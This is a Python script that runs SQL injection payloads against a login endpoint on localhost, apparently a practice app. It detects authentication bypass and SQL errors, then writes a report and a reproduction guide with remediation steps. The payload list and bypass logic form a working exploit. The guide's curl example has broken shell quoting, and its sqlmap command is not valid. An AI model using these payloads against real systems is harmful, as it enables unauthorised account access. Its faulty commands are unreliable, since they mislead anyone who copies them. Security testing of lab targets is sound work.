import requests
import json
import time
from datetime import datetime

def send_login_request(email, password):
    """Send login request and return response details"""
    url = 'http://127.0.0.1:3000/rest/user/login'
    payload = {
        'email': email,
        'password': password
    }
    try:
        response = requests.post(url, json=payload, timeout=10)
        return {
            'status_code': response.status_code,
            'body': response.text,
            'headers': dict(response.headers),
            'time': response.elapsed.total_seconds()
        }
    except Exception as e:
        return {'error': str(e)}

# Test payloads for SQL injection
payloads = [
    # Normal login (baseline)
    ('test@example.com', 'password123'),
    
    # Basic OR 1=1 bypass
    ("admin'--", 'anything'),
    ("' OR '1'='1", 'x'),
    ("' OR '1'='1' --", ''),
    ("' OR 1=1--", ''),
    
    # Union-based
    ("' UNION SELECT 1,2,3--", 'x'),
    
    # Comment syntax variants
    ("admin'#", 'x'),
    ("admin'/*", 'x'),
]

print("=" * 60)
print(f"SQL Injection Test - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
print("Target: http://127.0.0.1:3000/rest/user/login")
print("=" * 60)

results = []
for i, (email, password) in enumerate(payloads):
    print(f"\n[Test {i+1}] Email: '{email}' | Password: '{password}'")
    resp = send_login_request(email, password)
    results.append({
        'test_num': i + 1,
        'email': email,
        'password': password,
        'response': resp
    })
    
    print(f"Status: {resp.get('status_code', 'ERROR')}")
    if 'error' not in resp:
        print(f"Time: {resp['time']:.3f}s")
        # Parse body if JSON
        try:
            json_resp = json.loads(resp['body'])
            print(f"Body preview: {str(json_resp)[:200]}...")
        except:
            print(f"Body preview: {resp['body'][:200]}...")
    else:
        print(f"Error: {resp['error']}")

# Analysis
print("\n" + "=" * 60)
print("ANALYSIS")
print("=" * 60)

vulnerable = False
findings = []

for r in results:
    resp = r['response']
    if 'error' in resp:
        continue
    
    # Check for SQL error messages
    error_patterns = ['syntax error', 'sql error', 'mysql', 'oracle', 'postgres', 
                     'column count', 'near', 'unexpected']
    body_lower = resp.get('body', '').lower()
    
    for pattern in error_patterns:
        if pattern in body_lower:
            findings.append(f"SQL Error Pattern: '{pattern}' found in response")
            vulnerable = True
            print(f"[!] Potential SQL error detected with payload: {r['email']}")
    
    # Check for successful auth when it shouldn't be
    if any(keyword in r['email'].lower() for keyword in ['or', 'union', '--']):
        status = resp.get('status_code', 0)
        body_lower = resp.get('body', '').lower()
        success_patterns = ['success', 'welcome', 'token', 'authenticated', 'logged']
        
        if any(p in body_lower for p in success_patterns) and status in [200, 201]:
            findings.append(f"Authentication bypass: {r['email']} returned success")
            vulnerable = True
            print(f"[!] AUTH BYPASS DETECTED with payload: {r['email']}")

if not vulnerable:
    print("[.] No clear SQL injection vulnerability detected in initial tests")
else:
    print("\n[FINDINGS SUMMARY]")
    for f in findings:
        print(f"  - {f}")

# Write report to file
report = {
    'timestamp': datetime.now().isoformat(),
    'target': 'http://127.0.0.1:3000/rest/user/login',
    'vulnerable': vulnerable,
    'findings': findings,
    'all_results': results
}

with open('/tmp/sqli_report.json', 'w') as f:
    json.dump(report, f, indent=2, default=str)
print(f"\n[+] Full report saved to /tmp/sqli_report.json")

# Create reproduction guide
repro_guide = """SQL INJECTION - REPRODUCTION GUIDE
==================================

TARGET: http://127.0.0.1:3000/rest/user/login
METHOD: POST
CONTENT-TYPE: application/json

VULNERABLE FIELD: 'email' parameter

FINDINGS:
"""

if vulnerable:
    repro_guide += "CRITICAL: SQL Injection vulnerability detected!\n\n"
    for f in findings[:5]:  # Top findings only
        repro_guide += f"- {f}\n"
else:
    repro_guide += "No conclusive SQL injection found, but manual testing recommended.\n"

repro_guide += """
HOW TO REPRODUCE (if vulnerable):
---------------------------------

1. Send HTTP request:
   POST /rest/user/login
   Content-Type: application/json
   
2. Use payload in 'email' field:
   Example: {"email": "admin'--", "password": "x"}
   Or:       {"email": "' OR '1'='1", "password": "x"}

3. Observe response:
   - SQL error messages indicate injection point
   - Successful authentication with invalid credentials = auth bypass
   - Different response times/content = possible Boolean/Time-based SQLi

TOOLS TO USE:
- curl: curl -X POST http://127.0.0.1:3000/rest/user/login \
          -H "Content-Type: application/json" \
          -d '{"email": "admin'--", "password": "x"}'

- sqlmap (if available):
  curl ... | sqlmap --data=@payload.txt -v

REMEDIATION:
-----------
1. Use parameterized queries / prepared statements
2. Never concatenate user input into SQL strings
3. Implement ORM with proper escaping
4. Validate and sanitize all inputs
5. Use least privilege DB accounts
6. Add WAF rules for SQL patterns
"""

with open('/tmp/sqli_repro_guide.md', 'w') as f:
    f.write(repro_guide)
print(f"[+] Reproduction guide saved to /tmp/sqli_repro_guide.md")

print("\nDone!")
